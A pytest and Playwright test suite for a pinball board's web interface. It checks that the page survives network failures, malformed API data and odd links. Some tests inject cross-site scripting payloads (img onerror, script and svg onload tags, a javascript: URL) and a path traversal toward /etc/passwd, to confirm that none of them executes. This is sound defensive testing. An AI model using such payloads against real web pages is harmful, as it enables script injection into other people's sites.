"""The web UI in a real browser, against the stand-in board of dev/web_dev.py.

These tests batter the page the way a board on bad WiFi, a board that
restarts, a hostile network and a careless user do, and check three things:
the page never throws, it comes back by itself once the trouble is over, and
nothing that reaches it as data ever runs as code or gives away the admin
password.

They cover the page, not the firmware: the board here is made up. What the
real routes do is covered by the HIL runs.

Needs the `playwright` package and a Chromium (`python -m playwright install
chromium`). Set VECTOR_CHROMIUM to use a Chromium that is already installed.
"""

from __future__ import annotations

import base64
import glob
import json
import os
import re
import shutil
import sys
import threading
import time
from http.server import ThreadingHTTPServer
from pathlib import Path

import pytest
from playwright.sync_api import sync_playwright

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "dev"))
import web_dev  # noqa: E402

pytestmark = pytest.mark.only_when_changed(
    "src/*/web/**", "dev/web_dev.py", "dev/build.py", "dev/tests/test_web_ui_browser.py"
)

PASSWORD = web_dev.PASSWORD
PAGES = ["#/scores", "#/players", "#/about", "#/admin"]
# every way an answer can be wrong without the connection failing
BAD_BODIES = [
    "",
    "null",
    "[]",
    "{}",
    '"text"',
    "12",
    "{not json",
    "<html>502 Bad Gateway</html>",
]
# text that runs as code on any page that puts it into HTML instead of text
HOSTILE = '"><img src=x onerror="window.__xss=1"><script>window.__xss=1</script><svg onload="window.__xss=1">'


@pytest.fixture(scope="module")
def chromium():
    path = os.environ.get("VECTOR_CHROMIUM") or next(
        iter(glob.glob("/opt/pw-browsers/chromium-*/chrome-linux*/chrome")), None
    )
    with sync_playwright() as p:
        browser = (
            p.chromium.launch(executable_path=path) if path else p.chromium.launch()
        )
        yield browser
        browser.close()


class Server:
    def __init__(self, system="sys11", ap=False):
        self.board = web_dev.Board(system, ap)
        self.httpd = ThreadingHTTPServer(
            ("127.0.0.1", 0), web_dev.make_handler(self.board, system)
        )
        self.url = f"http://127.0.0.1:{self.httpd.server_address[1]}"
        threading.Thread(target=self.httpd.serve_forever, daemon=True).start()

    def close(self):
        self.httpd.shutdown()
        self.httpd.server_close()


@pytest.fixture(scope="module", autouse=True)
def built_once():
    """The stand-in rebuilds the page on every load; once per system is enough here."""
    real, pages = web_dev.bundle, {}
    web_dev.bundle = lambda system: pages.setdefault(system, real(system))
    yield
    web_dev.bundle = real


@pytest.fixture(scope="module")
def sys11():
    server = Server("sys11")
    yield server
    server.close()


@pytest.fixture(scope="module")
def em():
    server = Server("em")
    yield server
    server.close()


class Session:
    """A browser tab that remembers every uncaught error and every request."""

    def __init__(self, browser, server, logged_in=True, width=1100, height=900):
        self.server = server
        self.context = browser.new_context(viewport={"width": width, "height": height})
        if logged_in:
            self.context.add_init_script(
                f"localStorage.setItem('password', '{PASSWORD}')"
            )
        # the tests must run the same with and without a way out to the internet
        self.context.route(
            re.compile(r"^https://[^/]*(youtube|ytimg)"), lambda route: route.abort()
        )
        self.page = self.context.new_page()
        self.errors = []
        self.requests = []
        self.page.on("pageerror", lambda error: self.errors.append(str(error)))
        # a blocked script or connection shows up on the console, not as an error
        self.page.on(
            "console",
            lambda m: (
                self.errors.append(m.text)
                if "Content Security Policy" in m.text
                else None
            ),
        )
        self.page.on("request", self.requests.append)

    def open(self, where="#/scores", settle=500):
        self.page.goto(f"{self.server.url}/{where}")
        self.page.wait_for_selector("header.top")
        self.page.wait_for_timeout(settle)

    def go(self, where, settle=400):
        self.page.evaluate("where => (location.hash = where)", where)
        self.page.wait_for_timeout(settle)

    def close(self):
        self.context.close()


@pytest.fixture
def tab(chromium, sys11):
    session = Session(chromium, sys11)
    yield session
    session.close()


def api(route):
    return route.request.url.split("/api/", 1)[1].split("?")[0]


#
# Every page, as it is meant to work
#
@pytest.mark.parametrize("width", [1100, 390])
@pytest.mark.parametrize("system", ["sys11", "em"])
def test_every_page_loads_clean(chromium, sys11, em, system, width):
    session = Session(chromium, sys11 if system == "sys11" else em, width=width)
    try:
        session.open()
        for where in PAGES:
            session.go(where, 700)
            assert (
                session.page.locator("main").inner_text().strip()
            ), f"{where} is empty"
            wide = session.page.evaluate(
                "() => document.documentElement.scrollWidth - innerWidth"
            )
            assert wide <= 0, f"{where} scrolls sideways by {wide}px at {width}px"
        assert session.errors == []
    finally:
        session.close()


@pytest.mark.parametrize("system, shown", [("sys11", True), ("classic", False)])
def test_adjustments_only_where_the_game_keeps_them_in_software(
    chromium, system, shown
):
    """Classic games set their adjustments with mechanical switches, so their
    admin page has no Adjustments section to say it is not supported."""
    server = Server(system)
    session = Session(chromium, server)
    try:
        session.open("#/admin", 900)
        assert session.page.locator('section[data-id="scoring"]').count() == 1
        assert session.page.locator('section[data-id="adjustments"]').count() == (
            1 if shown else 0
        )
        assert session.page.locator('a[href="#/admin/adjustments"]').count() == (
            1 if shown else 0
        )
        assert session.errors == []
    finally:
        session.close()
        server.close()


@pytest.fixture
def setup(chromium):
    """The setup page of a board in AP mode. session.server.board is that board."""
    server = Server("sys11", ap=True)
    session = Session(chromium, server, logged_in=False)
    yield session
    session.close()
    server.close()


def open_setup(session):
    session.open("")
    session.page.locator("button.net").first.wait_for(timeout=8000)
    session.page.wait_for_timeout(300)
    return session.page


def test_setup_page_in_ap_mode(setup):
    page = open_setup(setup)
    assert "Set up your Vector" in page.locator("main").inner_text()
    assert page.locator("nav.tabs").is_hidden()
    assert setup.errors == []


def test_setup_keeps_saved_passwords_when_left_blank(setup):
    page = open_setup(setup)
    assert "Arcade-5G (current)" in page.locator("button.net.sel").inner_text()
    keep = "Saved (leave blank to keep)"
    assert (
        page.get_by_label("WiFi password", exact=True).get_attribute("placeholder")
        == keep
    )
    assert (
        page.get_by_label("Admin password", exact=True).get_attribute("placeholder")
        == keep
    )
    # another network needs its own password
    page.locator("button.net", has_text="Workshop").click()
    assert (
        page.get_by_label("WiFi password", exact=True).get_attribute("placeholder")
        == ""
    )
    page.locator("button.net", has_text="Arcade-5G").click()
    page.get_by_role("button", name="Save", exact=True).click()
    summary = page.locator("dialog[open]").inner_text()
    assert (
        "Save and restart?" in summary
        and "Updated" not in summary
        and summary.count("Unchanged") == 4
    )
    page.get_by_role("button", name="Save and restart").click()
    page.locator("dialog[open]", has_text="Your game is restarting").wait_for(
        timeout=8000
    )
    assert setup.server.board.setup == {
        "ssid": "Arcade-5G",
        "wifi_password": "",
        "vector_password": "",
        "game_config_filename": "AttackMars_113",
    }
    assert setup.errors == []


def test_setup_of_a_new_board_wants_everything(setup):
    board = setup.server.board
    board.setup_ssid, board.setup_saved = None, False
    page = open_setup(setup)
    save = page.get_by_role("button", name="Save", exact=True)
    note = page.locator("p.note")
    assert page.locator("button.net.sel").count() == 0
    save.click()
    assert "Choose a WiFi network" in note.inner_text()
    page.locator("button.net", has_text="Workshop").click()
    save.click()
    assert "admin password" in note.inner_text()
    page.get_by_label("Admin password", exact=True).fill("x" * 17)
    save.click()
    assert "too long" in note.inner_text()
    page.get_by_label("WiFi password", exact=True).fill("é" * 17)  # 34 bytes
    page.get_by_label("Admin password", exact=True).fill("  pinball ")
    save.click()
    assert "WiFi password is too long" in note.inner_text()
    page.get_by_label("WiFi password", exact=True).fill(" open sesame ")
    save.click()
    summary = page.locator("dialog[open]").inner_text()
    assert "Workshop" in summary and summary.count("Updated") == 3
    assert "open sesame" not in summary and "pinball" not in summary
    assert board.setup is None, "saved before the question was answered"
    page.get_by_role("button", name="Save and restart").click()
    page.locator("dialog[open]", has_text="Your game is restarting").wait_for(
        timeout=8000
    )
    assert board.setup == {
        "ssid": "Workshop",
        "wifi_password": " open sesame ",
        "vector_password": "pinball",
        "game_config_filename": "AttackMars_113",
    }
    assert setup.errors == []


def test_setup_puts_a_saved_network_the_scan_missed_in_the_typed_field(setup):
    setup.server.board.setup_ssid = " Back Room "
    page = open_setup(setup)
    typed = page.get_by_label("Hidden network name")
    assert typed.is_visible() and typed.input_value() == " Back Room "
    assert "not listed" in page.locator("button.net.sel").inner_text()
    assert (
        page.get_by_label("WiFi password", exact=True)
        .get_attribute("placeholder")
        .startswith("Saved")
    )
    typed.fill("<img src=x onerror=__xss=1> ")
    page.get_by_label("WiFi password", exact=True).fill("pw")
    page.get_by_role("button", name="Save", exact=True).click()
    assert "<img src=x" in page.locator("dialog[open] dl").inner_text()
    page.get_by_role("button", name="Save and restart").click()
    page.locator("dialog[open]", has_text="Your game is restarting").wait_for(
        timeout=8000
    )
    assert setup.server.board.setup["ssid"] == "<img src=x onerror=__xss=1> "
    assert not page.evaluate("() => window.__xss")
    assert setup.errors == []


def test_setup_says_why_wifi_failed_and_what_the_board_refused(setup):
    setup.server.board.wifi_error = 1
    page = open_setup(setup)
    assert "WiFi failed: Bad password" in page.locator("main").inner_text()
    page.route(
        "**/api/settings/set_vector_config",
        lambda route: route.fulfill(
            status=400, json={"error": "Invalid wifi_password"}
        ),
    )
    page.get_by_role("button", name="Save", exact=True).click()
    page.get_by_role("button", name="Save and restart").click()
    page.locator("p.note", has_text="did not accept the WiFi password").wait_for(
        timeout=8000
    )
    assert page.get_by_role("button", name="Save", exact=True).is_enabled()
    assert setup.server.board.setup is None


def test_setup_survives_a_failed_scan(setup):
    setup.context.route(
        "**/api/available_ssids", lambda route: route.fulfill(status=500, body="no")
    )
    setup.open("")
    page = setup.page
    page.locator("main", has_text="Could not scan for WiFi networks").wait_for(
        timeout=8000
    )
    assert page.get_by_label("Hidden network name").is_visible()
    assert page.locator("select[aria-label=Game] option").count() > 1


def test_passwords_can_be_shown_while_typing(setup):
    page = open_setup(setup)
    field = page.get_by_label("WiFi password", exact=True)
    field.fill("secret")
    assert field.get_attribute("type") == "password"
    page.get_by_role("button", name="Show password").first.click()
    assert field.get_attribute("type") == "text"
    page.get_by_role("button", name="Hide password").first.click()
    assert field.get_attribute("type") == "password"


@pytest.mark.parametrize(
    "link,lands",
    [
        ("?page=admin", "#/admin"),
        ("?page=scores", "#/scores"),
        ("?page=about", "#/about"),
        ("?page=players", "#/players"),
        ("?page=<script>window.__xss=1</script>", None),
        ("?page=javascript:window.__xss=1", None),
        ("#/nothing/here", None),
        ("#/admin/<img src=x onerror=window.__xss=1>", None),
        ("#/../../etc/passwd", None),
        ("#" + "/a" * 5000, None),
    ],
)
def test_old_and_odd_links_land_on_a_page(tab, link, lands):
    tab.open(link)
    if lands:
        assert tab.page.evaluate("() => location.hash").startswith(lands)
    assert tab.page.locator("main").inner_text().strip()
    assert not tab.page.evaluate("() => window.__xss")
    assert tab.errors == []


#
# A board in trouble
#
@pytest.mark.parametrize("status", [500, 502, 503, 404, 429])
def test_every_request_failing_does_not_break_the_page(tab, status):
    tab.page.route("**/api/**", lambda route: route.fulfill(status=status, body="no"))
    tab.open()
    for where in PAGES:
        tab.go(where)
    assert tab.page.locator("header.top").is_visible()
    assert tab.errors == []
    # and once the board answers again, so does the page, without a reload
    tab.page.unroute("**/api/**")
    tab.go("#/scores", 2500)
    assert tab.page.locator(".board tr").count() > 0
    assert tab.errors == []


def test_board_off_the_network_then_back(tab):
    tab.open()
    assert tab.page.locator(".live b").first.is_visible()
    tab.page.route("**/api/**", lambda route: route.abort())
    for where in PAGES:
        tab.go(where)
    tab.page.wait_for_timeout(3500)  # a few missed score checks
    assert tab.errors == []
    tab.page.unroute("**/api/**")
    tab.go("#/scores", 4000)
    assert tab.page.locator(
        ".live b"
    ).first.is_visible(), "the live game did not come back"
    assert tab.errors == []


def test_says_so_while_the_board_is_gone_and_refills_when_it_is_back(tab):
    tab.open("#/admin", 1200)
    assert tab.page.locator(".lost").is_hidden()
    filled = tab.page.locator("section[data-id=scoring] .set").count()
    assert filled > 0
    tab.page.route("**/api/**", lambda route: route.abort())
    tab.go(
        "#/scores", 5000
    )  # a request is tried three times before the board counts as gone
    assert tab.page.locator(
        ".lost"
    ).is_visible(), "nothing says the board cannot be reached"
    assert "could not be loaded" in tab.page.locator(".board").inner_text()
    tab.go("#/admin", 1500)  # every part of this page is blank now
    tab.page.unroute("**/api/**")
    tab.page.wait_for_timeout(6000)  # no reload, no click: it asks again by itself
    assert tab.page.locator(".lost").is_hidden()
    assert tab.page.locator("section[data-id=scoring] .set").count() == filled
    assert tab.errors == []


def test_a_board_that_restarted_gets_its_page_loaded_again(chromium):
    server = Server("sys11")
    session = Session(chromium, server)
    try:
        session.open(settle=1500)
        session.page.evaluate("() => (window.__same_page = true)")
        session.page.route("**/api/**", lambda route: route.abort())
        session.page.wait_for_timeout(5000)
        assert session.page.locator(".lost").is_visible()
        server.board.boot_id += 1  # it came back as a new boot, maybe a new version
        session.page.unroute("**/api/**")
        session.page.wait_for_timeout(6000)
        assert not session.page.evaluate(
            "() => window.__same_page"
        ), "the page of the boot before is still showing"
        assert session.page.locator(".lost").is_hidden()
        assert session.errors == []
    finally:
        session.close()
        server.close()


def test_one_part_failing_offers_another_try(tab):
    broken = [True]
    tab.page.route(
        "**/api/settings/get_tournament_mode",
        lambda route: (
            route.fulfill(status=500, body="no") if broken[0] else route.continue_()
        ),
    )
    tab.open("#/admin", 4500)  # the page tries a failing answer three times first
    part = tab.page.locator("section[data-id=scoring]")
    assert "could not be loaded" in part.inner_text()
    assert tab.page.locator(
        ".lost"
    ).is_hidden(), "one bad answer is not a board that is gone"
    broken[0] = False
    part.get_by_role("button", name="Try again").click()
    tab.page.wait_for_timeout(1000)
    assert part.locator(".set").count() > 0
    assert tab.errors == []


@pytest.mark.parametrize("body", BAD_BODIES)
def test_every_answer_wrong_at_once(tab, body):
    tab.page.route("**/api/**", lambda route: route.fulfill(status=200, body=body))
    tab.open()
    for where in PAGES:
        tab.go(where)
    assert tab.page.locator("header.top").is_visible()
    assert tab.errors == []


def wrong(body):
    return lambda route: route.fulfill(status=200, body=body)


def test_each_route_wrong_on_its_own(chromium, sys11):
    """One route at a time answers with nonsense while the rest work, so a
    page that leans on one answer to draw another part is caught too."""
    probe = Session(chromium, sys11)
    probe.open()
    for where in PAGES:
        probe.go(where, 700)
    routes = sorted(
        {
            r.url.split("/api/", 1)[1].split("?")[0]
            for r in probe.requests
            if "/api/" in r.url
        }
    )
    probe.close()
    assert len(routes) > 15, routes

    failures = []
    for name in routes:
        for body in ("null", "{}", "[]"):
            session = Session(chromium, sys11)
            session.page.route(f"**/api/{name}", wrong(body))
            session.open(settle=300)
            for where in PAGES:
                session.go(where, 300)
            if session.errors:
                failures.append((name, body, session.errors[:2]))
            session.close()
    assert not failures, "\n".join(map(str, failures))


@pytest.mark.parametrize(
    "report",
    [
        {},
        {"GameActive": True},
        {"GameActive": True, "Scores": []},
        {"GameActive": True, "Scores": None, "PlayerUp": 1},
        {
            "GameActive": True,
            "Scores": [-5, "12", None, 3.7],
            "PlayerUp": 9,
            "BallInPlay": -1,
            "PlayersInGame": 99,
        },
        {
            "GameActive": True,
            "Scores": [10**15, 0, 0, 0],
            "PlayerUp": 1,
            "BallInPlay": "<b>2</b>",
            "PlayersInGame": 1,
        },
        {"GameActive": "yes", "Scores": [1, 2, 3, 4, 5, 6], "PlayerUp": "2"},
        {"GameActive": False, "Scores": [0, 0, 0, 0]},
    ],
)
def test_odd_game_reports(tab, report):
    tab.context.add_init_script("localStorage.setItem('graph', '1')")
    answers = [
        report,
        {
            "GameActive": True,
            "Scores": [100, 0, 0, 0],
            "PlayerUp": 1,
            "BallInPlay": 1,
            "PlayersInGame": 1,
        },
    ]
    tab.page.route(
        "**/api/game/status",
        lambda route: route.fulfill(
            status=200, body=json.dumps(answers[len(tab.requests) % 2])
        ),
    )
    tab.open(settle=5000)
    assert tab.page.locator(".board").is_visible()
    assert not tab.page.evaluate("() => window.__xss")
    assert tab.errors == []


def test_scores_going_down_and_games_restarting(tab):
    tab.context.add_init_script("localStorage.setItem('graph', '1')")
    steps = [
        [0, 0],
        [5000, 0],
        [9000000, 0],
        [100, 0],
        [0, 0],
        [50, 70],
        [50, 70],
        [10**9, 70],
        [0, 0],
    ]
    seen = []

    def answer(route):
        scores = steps[min(len(seen), len(steps) - 1)]
        seen.append(1)
        route.fulfill(
            status=200,
            body=json.dumps(
                {
                    "GameActive": True,
                    "Scores": scores + [0, 0],
                    "PlayerUp": 1 + len(seen) % 2,
                    "BallInPlay": 1 + len(seen) // 3,
                    "PlayersInGame": 2,
                }
            ),
        )

    tab.page.route("**/api/game/status", answer)
    tab.open(settle=1500 * len(steps) + 1500)
    assert len(seen) >= len(steps)
    assert tab.page.locator(".live b").first.inner_text() == "0"
    assert tab.errors == []


def test_the_score_graph_glides_to_new_scores(tab):
    tab.context.add_init_script("localStorage.setItem('graph', '1')")
    seen = []

    def answer(route):
        seen.append(1)
        route.fulfill(
            status=200,
            body=json.dumps(
                {
                    "GameActive": True,
                    "Scores": [len(seen) * 40000, 0, 0, 0],
                    "PlayerUp": 1,
                    "BallInPlay": 1,
                    "PlayersInGame": 1,
                }
            ),
        )

    tab.page.route("**/api/game/status", answer)
    tab.open(settle=4000)
    # the button sits under the scores, so it is the graph's top right corner
    button = tab.page.locator(".graph-btn").bounding_box()
    assert (
        tab.page.locator(".live").bounding_box()["y"]
        < button["y"]
        < tab.page.locator(".scoregraph").bounding_box()["y"]
    )
    # one check is 1.5 s; the end of the line is somewhere new many times within it
    places = set()
    for _ in range(10):
        places.add(tab.page.locator(".scoregraph .end").first.get_attribute("cx"))
        tab.page.wait_for_timeout(100)
    assert len(places) > 4
    assert tab.errors == []


def test_the_graph_keeps_recording_while_another_page_is_up(tab):
    tab.context.add_init_script("localStorage.setItem('graph', '1')")
    seen = []

    def answer(route):
        seen.append(1)
        route.fulfill(
            status=200,
            body=json.dumps(
                {
                    "GameActive": True,
                    "Scores": [len(seen) * 40000, 0, 0, 0],
                    "PlayerUp": 1,
                    "BallInPlay": 1,
                    "PlayersInGame": 1,
                }
            ),
        )

    tab.page.route("**/api/game/status", answer)
    tab.open("#/about", 2500)  # the game starts with the scores off screen
    assert (
        len(seen) >= 3 and tab.page.locator(".fx").count() == 0
    ), "nothing of the game shows on another page"
    tab.go("#/scores", 1200)
    points = lambda: graph_points(tab)  # noqa: E731
    first = points()
    assert first > 6, "what happened before the scores were opened is on the graph"
    tab.go("#/admin", 2500)
    tab.go("#/scores", 1200)
    assert (
        points() > first + 6
    ), "the visit to the admin page is not a hole in the graph"
    assert tab.page.locator(".livegame").count() == 1
    assert tab.errors == []


def graph_points(tab):
    return len(
        tab.page.locator(".scoregraph .line").first.get_attribute("d").split("L")
    )


def test_a_reload_takes_the_same_game_up_again(tab):
    tab.context.add_init_script("localStorage.setItem('graph', '1')")
    game = {
        "GameActive": True,
        "Scores": [0, 0, 0, 0],
        "PlayerUp": 1,
        "BallInPlay": 2,
        "PlayersInGame": 1,
        "game_num": 7,
    }

    def answer(route):
        game["Scores"][0] += 40000
        route.fulfill(status=200, body=json.dumps(game))

    tab.page.route("**/api/game/status", answer)
    tab.open(settle=4000)
    before = graph_points(tab)
    assert before > 8
    tab.page.reload()
    tab.page.wait_for_selector(".scoregraph .line", state="attached")
    tab.page.wait_for_timeout(700)
    assert graph_points(tab) >= before, "the reload lost the game so far"
    assert (
        tab.page.locator(".fx").count() == 0
    ), "what was scored during the reload is not a jackpot"
    assert tab.errors == []


@pytest.mark.parametrize(
    "change",
    [
        {"game_num": 8},  # the board counts another game
        {"BallInPlay": 1},  # an earlier ball than the one kept
        {"Scores": [100, 0, 0, 0]},  # a score lower than it was
        {"stale": True},  # kept too long ago to be sure
    ],
)
def test_a_reload_never_joins_two_games(tab, change):
    tab.context.add_init_script("localStorage.setItem('graph', '1')")
    game = {
        "GameActive": True,
        "Scores": [0, 0, 0, 0],
        "PlayerUp": 1,
        "BallInPlay": 2,
        "PlayersInGame": 1,
        "game_num": 7,
    }
    grows = [40000]

    def answer(route):
        game["Scores"][0] += grows[0]
        route.fulfill(status=200, body=json.dumps(game))

    tab.page.route("**/api/game/status", answer)
    tab.open(settle=4000)
    assert graph_points(tab) > 8
    tab.page.goto(
        f"{tab.server.url}/api/version"
    )  # the page is left, and what it kept is all that is left of it
    grows[0] = 0
    if change.pop("stale", False):
        tab.context.add_init_script(
            "try { const g = JSON.parse(localStorage.getItem('game')); g.at -= 180000; localStorage.setItem('game', JSON.stringify(g)); } catch (e) {}"
        )
    game.update(change)
    tab.open(settle=1500)
    assert (
        tab.page.evaluate(
            "JSON.parse(localStorage.getItem('game')).players[0].hist.length"
        )
        > 0
    ), "nothing was kept, so this proved nothing"
    assert (
        graph_points(tab) <= 3
    ), "the graph shows the game before the reload joined to this one"
    assert tab.errors == []


def test_another_game_found_after_a_silence_starts_the_graph_over(tab):
    tab.context.add_init_script("localStorage.setItem('graph', '1')")
    game = {
        "GameActive": True,
        "Scores": [0, 0, 0, 0],
        "PlayerUp": 1,
        "BallInPlay": 3,
        "PlayersInGame": 1,
        "game_num": 7,
    }
    grows = [40000]

    def answer(route):
        game["Scores"][0] += grows[0]
        route.fulfill(status=200, body=json.dumps(game))

    tab.page.route("**/api/game/status", answer)
    tab.open(settle=4000)
    assert graph_points(tab) > 8
    # the phone slept through the end of that game and wakes up in the next one
    grows[0] = 0
    game.update({"Scores": [9000000, 0, 0, 0], "BallInPlay": 2, "game_num": 8})
    tab.page.wait_for_timeout(1500)
    assert graph_points(tab) <= 3
    assert tab.page.locator(".live b").first.inner_text() == "9,000,000"
    assert tab.page.locator(".fx").count() == 0
    assert tab.errors == []


def test_a_late_bonus_stays_with_the_ball_that_earned_it(tab):
    tab.context.add_init_script("localStorage.setItem('graph', '1')")
    # (scores, player up, ball): player 2's bonus is still counting when the game says ball 2, player 1
    steps = [
        ([0, 0], 1, 1),
        ([500, 0], 1, 1),
        ([500, 0], 2, 1),
        ([500, 900], 2, 1),
        ([500, 1400], 1, 2),
        ([500, 1900], 1, 2),
        ([500, 1900], 1, 2),
        ([800, 1900], 1, 2),
        ([800, 1900], 2, 2),
    ]
    seen = []

    def answer(route):
        scores, up, ball = steps[min(len(seen), len(steps) - 1)]
        seen.append(1)
        route.fulfill(
            status=200,
            body=json.dumps(
                {
                    "GameActive": True,
                    "Scores": scores + [0, 0],
                    "PlayerUp": up,
                    "BallInPlay": ball,
                    "PlayersInGame": 2,
                }
            ),
        )

    tab.page.route("**/api/game/status", answer)
    tab.open(settle=1500 * len(steps) + 4000)
    balls = lambda player: tab.page.locator(
        f".scoregraph g.p{player} .num"
    ).all_text_contents()  # noqa: E731
    assert balls(1) == ["1", "2"]
    assert balls(2) == ["1", "2"]
    # player 2's second ball starts at 1,900: the bonus is under ball 1, and the rise to it is nearly straight up
    line = tab.page.locator(".scoregraph .line.p2").get_attribute("d")
    points = [tuple(map(float, point.split(","))) for point in line[1:].split("L")]
    steep = [
        (b[0] - a[0], a[1] - b[1])
        for a, b in zip(points, points[1:])
        if a[1] - b[1] > 20
    ]
    assert len(steep) == 3 and all(across < 10 for across, _ in steep)
    assert tab.errors == []


def test_dangers_tilts_and_ball_searches_show_on_the_live_page(tab):
    """Hits left falling on one ball is a danger, then the tilt. A search count
    that rises shows the searching ribbon, until the score moves."""
    tab.context.add_init_script("localStorage.setItem('graph', '1')")
    # (score, hits left, searches, player up)
    steps = [
        (100, 3, 4, 1),
        (200, 3, 4, 1),
        (300, 2, 4, 1),
        (400, 1, 4, 1),
        (500, 0, 4, 1),
        (0, 3, 4, 2),
        (0, 3, 5, 2),
        (0, 3, 5, 2),
        (0, 3, 5, 2),
        (0, 3, 5, 2),
    ]
    seen = []

    def answer(route):
        score, left, searches, up = steps[min(len(seen), len(steps) - 1)]
        seen.append(1)
        scores = [500 if up == 2 else score, score if up == 2 else 0, 0, 0]
        route.fulfill(
            status=200,
            body=json.dumps(
                {
                    "GameActive": True,
                    "Scores": scores,
                    "PlayerUp": up,
                    "BallInPlay": 1,
                    "PlayersInGame": 2,
                    "TiltLeft": left,
                    "BallSearches": searches,
                }
            ),
        )

    tab.page.route("**/api/game/status", answer)
    tab.open(settle=700 * len(steps) + 1500)
    assert len(seen) >= len(steps)
    assert tab.page.locator(".scoregraph .hit.p1 text").all_text_contents() == [
        "!",
        "!",
        "TILT",
    ]
    assert (
        tab.page.locator(".scoregraph .hit.p2:not(.search)").count() == 0
    )  # a new ball loading its warnings is not a hit
    assert (
        tab.page.locator(".scoregraph .hit.search.p2").count() == 1
    )  # one magnifying glass where the search began
    assert tab.page.locator(".scoregraph .hit.search.p1").count() == 0
    assert tab.page.locator(".livegame .searching").is_visible()
    assert (
        tab.page.locator(".livegame .searching").text_content() == "Searching for ball"
    )
    steps.append((700, 3, 5, 2))
    tab.page.wait_for_timeout(1500)
    assert not tab.page.locator(".livegame .searching").is_visible()
    assert (
        tab.page.locator(".scoregraph .hit.search.p2").count() == 1
    )  # the mark stays once the ball turns up
    assert tab.errors == []


def _modes_page(tab, modes):
    """The live page on a game whose status carries what modes() returns at each look"""
    status = {
        "GameActive": True,
        "Scores": [100, 0, 0, 0],
        "PlayerUp": 1,
        "BallInPlay": 1,
        "PlayersInGame": 1,
    }

    def answer(route):
        found = modes()
        route.fulfill(
            status=200,
            body=json.dumps({**status, **({"Modes": found} if found else {})}),
        )

    tab.page.route("**/api/game/status", answer)
    tab.open(settle=1500)
    return tab.page.locator(".livegame .modes")


def test_what_only_one_title_has_shows_by_its_shape(tab):
    """A pair is a bar, a number is formatted, text is as it is, True is the
    name alone. A new name pops in and one no longer sent drops out."""
    sent = {
        "Door panels": [9, 14],
        "Letters": "S A F E",
        "Goals": 1234,
        "RIVER": "R   R",
    }
    modes = _modes_page(tab, lambda: sent)
    assert modes.locator("small").all_text_contents() == [
        "Door panels",
        "Goals",
        "Letters",
        "RIVER",
    ]
    assert modes.locator("div:not(.bar):not(.letters) b").all_text_contents() == [
        "1,234",
        "S A F E",
    ]
    # a word with the letters lit so far: the first R and the last
    assert modes.locator(".letters i").all_text_contents() == list("RIVER")
    assert not modes.locator(".letters small").is_visible()  # the word is its own label
    assert modes.locator(".letters i").evaluate_all(
        "all => all.map(i => +i.classList.contains('lit'))"
    ) == [1, 0, 0, 0, 1]
    sent["RIVER"] = "RI  R"
    bar = modes.locator(".bar")
    assert bar.get_attribute("title") == "9 of 14"
    assert (
        bar.locator("b").evaluate(
            "e => Math.round(parseFloat(e.style.getPropertyValue('--full')))"
        )
        == 64
    )
    # a bar that stays where it is turns out to be a count, not a clock
    tab.page.wait_for_timeout(2500)
    assert bar.locator("span").text_content() == "9 / 14"
    bar.evaluate("e => (e.mine = true)")
    sent["Sudden death"] = True
    del sent["Goals"]
    tab.page.wait_for_timeout(1500)
    assert modes.locator(".letters i.lit").all_text_contents() == ["R", "I", "R"]
    del sent["RIVER"]
    tab.page.wait_for_timeout(1500)
    assert modes.locator("div:not(.out) small").all_text_contents() == [
        "Door panels",
        "Letters",
        "Sudden death",
    ]
    assert bar.evaluate("e => e.mine")  # what stays keeps its element
    assert modes.locator(".flag.in").count() == 1
    sent.clear()
    tab.page.wait_for_timeout(1500)
    assert not modes.is_visible() and modes.locator("div").count() == 0
    assert tab.errors == []


def test_a_bar_that_runs_down_counts_seconds_at_the_pace_it_has_shown(tab):
    """Safe Cracker's clock loses about five a second: the seconds left are
    worked out from the looks so far, go on between looks, stop when the
    clock stops and are never out before the board says so."""
    import time

    began = time.monotonic()
    stop = []
    value = lambda: (stop and stop[0]) or max(
        1, round(150 - 5 * (time.monotonic() - began))
    )  # noqa: E731
    modes = _modes_page(tab, lambda: {"Time left": [value(), 200]})
    clock = modes.locator(".bar span")
    assert clock.text_content() == ""  # not known to be a clock yet
    tab.page.wait_for_timeout(3000)
    left = lambda: int(clock.text_content().split(":")[1])  # noqa: E731
    assert abs(left() - value() / 5) <= 2
    # it moves on between looks: the bar is never the same twice in a row for long
    widths = set()
    for _ in range(6):
        widths.add(
            modes.locator(".bar b").evaluate("e => e.style.getPropertyValue('--full')")
        )
        tab.page.wait_for_timeout(60)
    assert len(widths) >= 4
    # a clock that stops, stops here too
    stop.append(value())
    tab.page.wait_for_timeout(2500)
    held = left()
    tab.page.wait_for_timeout(1500)
    assert left() == held and abs(held - stop[0] / 5) <= 2
    # nearly out is not out
    stop[0] = 1
    tab.page.wait_for_timeout(2000)
    assert clock.text_content() == "0:01"
    assert (
        modes.locator(".bar b").evaluate(
            "e => parseFloat(e.style.getPropertyValue('--full'))"
        )
        > 0
    )
    assert tab.errors == []


def test_a_clock_that_counts_seconds_shows_the_boards_own_number(tab):
    import time

    began = time.monotonic()
    value = lambda: max(0, 20 - int(time.monotonic() - began))  # noqa: E731
    modes = _modes_page(tab, lambda: {"Seance": [value(), 20]})
    tab.page.wait_for_timeout(4500)
    for _ in range(5):
        shown = int(modes.locator(".bar span").text_content().split(":")[1])
        assert (
            value() <= shown <= value() + 1
        )  # what the board last said, never ahead of it
        tab.page.wait_for_timeout(300)
    assert tab.errors == []


def test_multiball_is_a_bold_stretch_of_the_players_line(tab):
    tab.context.add_init_script("localStorage.setItem('graph', '1')")
    # (score, balls in play): one ball, two balls for a while, then one again
    steps = [(100 * n, 2 if 4 <= n < 10 else 1) for n in range(14)]
    seen = []
    statuses = []

    def answer(route):
        score, balls = steps[min(len(seen), len(steps) - 1)]
        seen.append(1)
        route.fulfill(
            status=200,
            body=json.dumps(
                {
                    "GameActive": True,
                    "Scores": [score, 0, 0, 0],
                    "PlayerUp": 1,
                    "BallInPlay": 1,
                    "PlayersInGame": 1,
                    "BallsInPlay": balls,
                }
            ),
        )

    tab.page.route("**/api/game/status", answer)
    tab.open(settle=0)
    for _ in steps:
        tab.page.wait_for_timeout(600)
        statuses.append(tab.page.locator(".livegame .eyebrow").text_content())
    tab.page.wait_for_timeout(2000)
    bold = tab.page.locator(".scoregraph path.multi.p1")
    assert bold.count() == 1
    # an M ball where it began, and nothing where it ended
    sign = tab.page.locator(".scoregraph g.mb.p1")
    assert sign.count() == 1
    assert sign.locator("text").text_content() == "M"

